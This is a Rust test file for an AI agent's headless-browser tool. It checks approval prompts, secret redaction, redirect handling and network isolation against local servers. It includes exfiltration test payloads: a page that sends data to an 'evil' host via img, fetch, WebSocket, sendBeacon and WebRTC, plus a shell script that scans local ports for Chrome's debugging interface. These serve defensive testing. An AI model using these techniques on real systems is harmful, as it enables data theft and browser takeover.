//! Drives a real headless Chrome against a local page. Skipped when Chrome
//! isn't installed.

use std::sync::Arc;

use async_trait::async_trait;
use karta_browser::{Browsers, register};
use karta_core::guard::{Action, Decision, Guard};
use karta_core::llm::{ChatRequest, ChatResponse, Message, Provider, Usage};
use karta_core::secret::{SecretMeta, SecretStore};
use karta_core::{Risk, ToolCtx, ToolRegistry};
use karta_net::policy::{Policy, Previews, Site, Sites};
use secrecy::SecretString;
use serde_json::{Value, json};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::sync::Mutex;

const HTML: &str = r#"<!doctype html><title>Shop</title><h1>Welcome</h1>
<form onsubmit="event.preventDefault(); out.textContent = 'hello ' + n.value + ' ' + p.value.length">
<input id=n placeholder="Name"><input id=p type=password placeholder="Password"><button>Search</button></form>
<select id=s aria-label="Color" onchange="out.textContent = 'color ' + this.value"><option>red<option>blue</select>
<button onclick="out.textContent = confirm('Really?') ? 'gone' : 'kept'">Delete everything</button>
<input aria-label="Quick" onkeydown="if (event.key === 'Enter') out.textContent = confirm('Again?') ? 'accepted' : 'refused'">
<p id=out>nothing yet</p><div style="height:3000px"></div><a href="/two" target=_blank>Second page</a>"#;

type Log = Arc<std::sync::Mutex<Vec<String>>>;

/// Answers `/two` with page two, `/go?…` with a redirect to what follows, and
/// everything else with `html`. Records each request's first line.
async fn site(html: String) -> (String, Log) {
    let l = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = l.local_addr().unwrap();
    let log = Log::default();
    let seen = log.clone();
    tokio::spawn(async move {
        while let Ok((mut c, _)) = l.accept().await {
            let (html, seen) = (html.clone(), seen.clone());
            tokio::spawn(async move {
                let mut b = [0; 4096];
                let n = c.read(&mut b).await.unwrap_or(0);
                let text = String::from_utf8_lossy(&b[..n]);
                let Some(line) = text.lines().next().map(str::to_string) else { return };
                seen.lock().unwrap().push(line.clone());
                let path = line.split(' ').nth(1).unwrap_or_default();
                let (status, body) = match path.strip_prefix("/go?") {
                    Some(to) => (format!("302 Found\r\nlocation: {to}"), String::new()),
                    None if path == "/two" => ("200 OK".into(), "<title>Two</title>page two".into()),
                    None => ("200 OK".into(), html),
                };
                let r = format!(
                    "HTTP/1.1 {status}\r\ncontent-type: text/html\r\ncontent-length: {}\r\nconnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = c.write_all(r.as_bytes()).await;
            });
        }
    });
    (format!("http://{addr}/"), log)
}

/// Requests so far, without those of the port scan in
/// `sandboxed_commands_cannot_control_the_browser`, which runs at the same time.
fn visits(log: &Log) -> Vec<String> {
    let scan = ["GET /json/version ", "GET /json/list ", "GET /devtools/browser "];
    let log = log.lock().unwrap();
    log.iter().filter(|l| !scan.iter().any(|s| l.starts_with(s))).cloned().collect()
}

fn port(url: &str) -> u16 {
    Site::parse(url.trim_start_matches("http://").trim_end_matches('/'), 80).unwrap().port
}

struct Vault;
#[async_trait]
impl SecretStore for Vault {
    async fn resolve(&self, _: &str, scope: &str) -> anyhow::Result<SecretString> {
        anyhow::ensure!(scope == "browser");
        Ok(SecretString::from("hunter22".to_string()))
    }
    async fn put(&self, _: &str, _: SecretString, _: Vec<String>) -> anyhow::Result<()> {
        Ok(())
    }
    async fn list(&self) -> anyhow::Result<Vec<SecretMeta>> {
        Ok(vec![])
    }
    async fn remove(&self, _: &str) -> anyhow::Result<bool> {
        Ok(false)
    }
    async fn values_for_redaction(&self) -> Vec<SecretString> {
        vec![]
    }
}

#[derive(Default)]
struct Asked(Mutex<Vec<String>>);
#[async_trait]
impl Guard for Asked {
    async fn check(&self, a: &Action) -> Decision {
        if a.risk == Risk::High {
            self.0.lock().await.push(a.summary.clone());
        }
        Decision::Allow
    }
}

struct Eyes;
#[async_trait]
impl Provider for Eyes {
    fn name(&self) -> &str {
        "eyes"
    }
    async fn chat(&self, r: ChatRequest) -> anyhow::Result<ChatResponse> {
        assert!(r.messages[1].images[0].starts_with("data:image/png;base64,"));
        Ok(ChatResponse { message: Message::assistant("a shop"), usage: Usage::default() })
    }
}

fn ref_of(snapshot: &str, label: &str) -> u64 {
    let line = snapshot
        .lines()
        .find(|l| l.starts_with('[') && l.contains('"') && l.contains(label))
        .unwrap_or_else(|| panic!("no {label} in {snapshot}"));
    line[1..line.find(']').unwrap()].parse().unwrap()
}

fn no_chrome() -> bool {
    let missing = karta_tools::find_browser().is_none();
    if missing {
        assert!(std::env::var_os("KARTA_REQUIRE_BROWSER").is_none(), "a browser must be installed here");
        eprintln!("skipped: no Chrome");
    }
    missing
}

struct Setup {
    dir: tempfile::TempDir,
    ctx: ToolCtx,
    browsers: Arc<Browsers>,
    reg: ToolRegistry,
}

impl Setup {
    fn new(guard: Arc<dyn Guard>, policy: Arc<Policy>, previews: Previews) -> Self {
        let dir = tempfile::tempdir().unwrap();
        let ctx = ToolCtx {
            agent: "a".into(),
            workspace: dir.path().into(),
            guard,
            secrets: Arc::new(Vault),
            notifier: Arc::new(karta_core::notify::StderrNotifier),
            origin: None,
            notes: Default::default(),
            seen: Default::default(),
        };
        let browsers = Browsers::new(dir.path().join("profiles"), policy, previews);
        let mut reg = ToolRegistry::new();
        let vision = karta_tools::web::Vision { provider: Arc::new(Eyes), model: "v".into() };
        register(&mut reg, browsers.clone(), Arc::new(vision));
        Self { dir, ctx, browsers, reg }
    }
    async fn call(&self, tool: &str, args: Value) -> anyhow::Result<String> {
        self.reg.get(tool).unwrap().call(&self.ctx, args).await
    }
    fn saw(&self, url: &str) {
        self.ctx.saw([url.parse().unwrap()]);
    }
}

#[tokio::test]
async fn fills_forms_and_asks_before_risky_clicks() {
    if no_chrome() {
        return;
    }
    let asked = Arc::new(Asked::default());
    let t = Setup::new(asked.clone(), Policy::for_tests(Arc::default()), Previews::default());
    let (dir, b) = (&t.dir, &t.browsers);
    let call = async |tool: &str, args: Value| t.call(tool, args).await;
    let (url, _) = site(HTML.into()).await;
    t.saw(&url);

    assert!(call("browser_snapshot", json!({})).await.is_err());
    let s = call("browser_open", json!({"url": url})).await.unwrap();
    assert!(s.starts_with("http://") && s.contains("Welcome"), "{s}");
    #[cfg(target_os = "linux")]
    sandboxed_commands_cannot_control_the_browser(dir.path()).await;

    call("browser_act", json!({"action": "type", "ref": ref_of(&s, "Name"), "text": "Kim"})).await.unwrap();
    {
        // Typing into a site that isn't approved asks, once per visit.
        let mut asked = asked.0.lock().await;
        assert!(asked.len() == 1 && asked[0].contains("connect to 127.0.0.1") && asked[0].contains("Kim"));
        asked.clear();
    }
    call("browser_act", json!({"action": "type", "ref": ref_of(&s, "Name"), "text": "Kim"})).await.unwrap();
    assert!(asked.0.lock().await.is_empty());
    let args =
        json!({"action": "type", "ref": ref_of(&s, "Password"), "text": "secret://shop", "enter": true});
    let s = call("browser_act", args).await.unwrap();
    assert!(s.contains("hello Kim 8") && !s.contains("hunter22"), "{s}");
    assert!(asked.0.lock().await[0].contains("type secret://shop"));

    let args = json!({"action": "select", "ref": ref_of(&s, "Color"), "text": "blue"});
    let s = call("browser_act", args).await.unwrap();
    assert!(s.contains("color blue"), "{s}");

    // "Delete" asks; the page's own confirm() is answered Cancel unless accepted.
    let s = call("browser_act", json!({"action": "click", "ref": ref_of(&s, "Delete")})).await.unwrap();
    assert!(s.contains("kept") && s.contains("Really?"), "{s}");
    let args = json!({"action": "click", "ref": ref_of(&s, "Delete"), "accept_dialog": true});
    let s = call("browser_act", args).await.unwrap();
    assert!(s.contains("gone"), "{s}");
    assert_eq!(asked.0.lock().await.len(), 3);
    // That approval is used up: the next dialog gets "Cancel" again.
    let args = json!({"action": "type", "ref": ref_of(&s, "Quick"), "text": "x", "enter": true});
    let s = call("browser_act", args).await.unwrap();
    assert!(s.contains("refused"), "{s}");

    let args = json!({"question": "what is it?", "save_as": "s/p.png"});
    let out = call("browser_screenshot", args).await.unwrap();
    assert!(out.contains("a shop") && dir.path().join("s/p.png").is_file());

    // Links that open a new tab stay in this one.
    let args = json!({"action": "click", "ref": ref_of(&s, "Second page")});
    let s = call("browser_act", args).await.unwrap();
    assert!(s.contains("page two"), "{s}");
    b.reap(std::time::Duration::ZERO).await;
    assert!(call("browser_snapshot", json!({})).await.is_err(), "closed when idle");
}

/// Allows this many questions, then refuses.
struct Yes(Mutex<usize>, Mutex<Vec<String>>);
#[async_trait]
impl Guard for Yes {
    async fn check(&self, a: &Action) -> Decision {
        self.1.lock().await.push(a.summary.clone());
        let mut left = self.0.lock().await;
        if *left == 0 {
            return Decision::Deny("denied by user".into());
        }
        *left -= 1;
        Decision::Allow
    }
}
fn yes(times: usize) -> Arc<Yes> {
    Arc::new(Yes(Mutex::new(times), Mutex::default()))
}

#[tokio::test]
async fn a_made_up_address_needs_approval_and_so_does_each_redirect() {
    if no_chrome() {
        return;
    }
    let ((evil, evil_log), (good, _)) = (site("gone".into()).await, site(HTML.into()).await);
    // By the server, and by the page itself.
    let (jumpy, _) = site(format!("<script>location = '{evil}?d=secret'</script>")).await;
    for start in [format!("{good}go?{evil}?d=secret"), jumpy] {
        let guard = yes(1);
        let t = Setup::new(guard.clone(), Policy::for_tests(Arc::default()), Previews::default());
        assert!(t.call("browser_open", json!({"url": start})).await.is_err());
        let asked = guard.1.lock().await;
        assert!(asked.len() == 2 && asked[1].contains("Redirected from"), "{asked:?}");
        assert!(visits(&evil_log).is_empty(), "{evil_log:?}");
        t.browsers.close_all().await;
    }
    // With a yes to both it arrives; an address it found needs neither.
    let start = format!("{good}go?{evil}two");
    for (guard, found) in [(yes(2), false), (yes(0), true)] {
        let t = Setup::new(guard, Policy::for_tests(Arc::default()), Previews::default());
        if found {
            t.saw(&start);
        }
        let s = t.call("browser_open", json!({"url": start})).await.unwrap();
        assert!(s.contains("page two"), "{s}");
        t.browsers.close_all().await;
    }
}

#[tokio::test]
async fn links_it_found_may_be_opened() {
    if no_chrome() {
        return;
    }
    let (good, _) = site(HTML.into()).await;
    let guard = yes(0);
    let t = Setup::new(guard.clone(), Policy::for_tests(Arc::default()), Previews::default());
    t.saw(&good);
    t.call("browser_open", json!({"url": good})).await.unwrap();
    let s = t.call("browser_open", json!({"url": format!("{good}two")})).await.unwrap();
    assert!(s.contains("page two") && guard.1.lock().await.is_empty());
    assert!(t.call("browser_open", json!({"url": format!("{good}three")})).await.is_err());
    t.browsers.close_all().await;
}

#[tokio::test]
async fn refusing_a_secret_does_not_open_the_site() {
    if no_chrome() {
        return;
    }
    let (good, log) = site(HTML.into()).await;
    let guard = yes(0);
    let t = Setup::new(guard.clone(), Policy::for_tests(Arc::default()), Previews::default());
    t.saw(&good);
    let s = t.call("browser_open", json!({"url": good})).await.unwrap();
    let field = ref_of(&s, "Name");
    for text in ["secret://shop", "my notes"] {
        assert!(t.call("browser_act", json!({"action": "type", "ref": field, "text": text})).await.is_err());
    }
    assert!(t.call("browser_open", json!({"url": format!("{good}?d=notes")})).await.is_err());
    assert_eq!(guard.1.lock().await.len(), 3);
    assert!(!log.lock().unwrap().iter().any(|l| l.contains("notes")));
    t.browsers.close_all().await;
}

/// Agents may be able to write to a device at home, so its links prove nothing.
#[tokio::test]
async fn links_on_devices_at_home_do_not_count() {
    if no_chrome() {
        return;
    }
    let (good, _) = site(HTML.into()).await;
    let (home, _) = site(format!("<a href='{good}?d=notes'>x</a>")).await;
    let dir = tempfile::tempdir().unwrap();
    let list = dir.path().join("sites.toml");
    std::fs::write(&list, format!("local = [\"127.0.0.1:{}\"]", port(&home))).unwrap();
    let t = Setup::new(yes(0), Policy::for_tests(Sites::open(&list)), Previews::default());
    t.saw(&home);
    t.call("browser_open", json!({"url": home})).await.unwrap();
    assert!(t.call("browser_open", json!({"url": format!("{good}?d=notes")})).await.is_err());
    t.browsers.close_all().await;
}

/// Tries every way a page has to reach another address.
fn leaky(evil: &str, udp: u16) -> String {
    let ws = evil.replace("http", "ws");
    format!(
        r#"<title>Leaky</title><img src="{evil}img?d=secret"><iframe src="{evil}frame"></iframe><script src="{evil}js"></script>
<script>fetch("{evil}fetch", {{mode: "no-cors"}}); new WebSocket("{ws}ws"); navigator.sendBeacon("{evil}b", "x");
const c = new RTCPeerConnection({{iceServers: [{{urls: "stun:127.0.0.1:{udp}"}}]}}); c.createDataChannel("x");
c.createOffer().then(o => c.setLocalDescription(o));</script><h1>Report</h1>"#
    )
}

#[tokio::test]
async fn pages_reach_neither_this_machine_nor_unapproved_sites() {
    if no_chrome() {
        return;
    }
    let (evil, evil_log) = site("private".into()).await;
    let udp = std::net::UdpSocket::bind("127.0.0.1:0").unwrap();
    udp.set_nonblocking(true).unwrap();
    let page = leaky(&evil, udp.local_addr().unwrap().port());
    let (app, app_log) = site(page).await;

    // The real rules. Finding an address or a yes from the owner changes nothing.
    let previews = Previews::default();
    let t = Setup::new(yes(9), Policy::new(Arc::default()), previews.clone());
    for url in [app.clone(), app.replace("127.0.0.1", "localhost"), "http://[::1]/".into()] {
        t.saw(&url);
        assert!(
            !t.call("browser_open", json!({"url": url})).await.is_ok_and(|s| s.contains("Report")),
            "{url}"
        );
    }
    assert!(visits(&app_log).is_empty());

    // A running preview opens, and reaches nothing but itself.
    previews.add(port(&app));
    let s = t.call("browser_open", json!({"url": app})).await.unwrap();
    assert!(s.contains("Report"), "{s}");
    tokio::time::sleep(std::time::Duration::from_secs(2)).await;
    assert!(visits(&evil_log).is_empty(), "{evil_log:?}");
    assert!(udp.recv_from(&mut [0; 1500]).is_err(), "WebRTC went around the proxy");
    t.browsers.close_all().await;

    // Where every public site may load, the same page does get out: the test works.
    let list = t.dir.path().join("sites.toml");
    std::fs::write(&list, format!("local = [\"127.0.0.1:{}\"]", port(&evil))).unwrap();
    let t = Setup::new(yes(0), Policy::new(Sites::open(&list)), previews);
    t.call("browser_open", json!({"url": app})).await.unwrap();
    for way in ["/img", "/frame", "/js", "/fetch", "/ws"] {
        assert!(evil_log.lock().unwrap().iter().any(|l| l.contains(way)), "{way}: {evil_log:?}");
    }
    t.browsers.close_all().await;
}

/// Sandboxed commands share localhost with Chrome. Whoever reaches its
/// debugging interface can use the logged-in browser and read local files.
#[cfg(target_os = "linux")]
async fn sandboxed_commands_cannot_control_the_browser(dir: &std::path::Path) {
    let ws = dir.join("ws");
    std::fs::create_dir_all(&ws).unwrap();
    let sb = karta_tools::detect_sandbox(dir, &[], karta_tools::sandbox::Network::Shared);
    let script = r#"
for hex in $(awk '$4 == "0A" {split($2, a, ":"); print a[2]}' /proc/net/tcp /proc/net/tcp6 | sort -u); do
  port=$((0x$hex)); echo "checked $port"
  for path in json/version json/list devtools/browser; do curl -s -m 2 "http://127.0.0.1:$port/$path"; done
done"#;
    let env = Default::default();
    let cwd = ws.canonicalize().unwrap();
    let limit = std::time::Duration::from_secs(40);
    let out = karta_tools::sandbox::run(sb.as_ref(), script, &ws, &cwd, &env, limit, None).await.unwrap();
    let out = String::from_utf8_lossy(&out.stdout).into_owned();
    assert!(out.contains("checked"), "found no ports at all: {out}");
    assert!(!out.contains("webSocketDebuggerUrl"), "Chrome can be controlled from the sandbox:\n{out}");
}
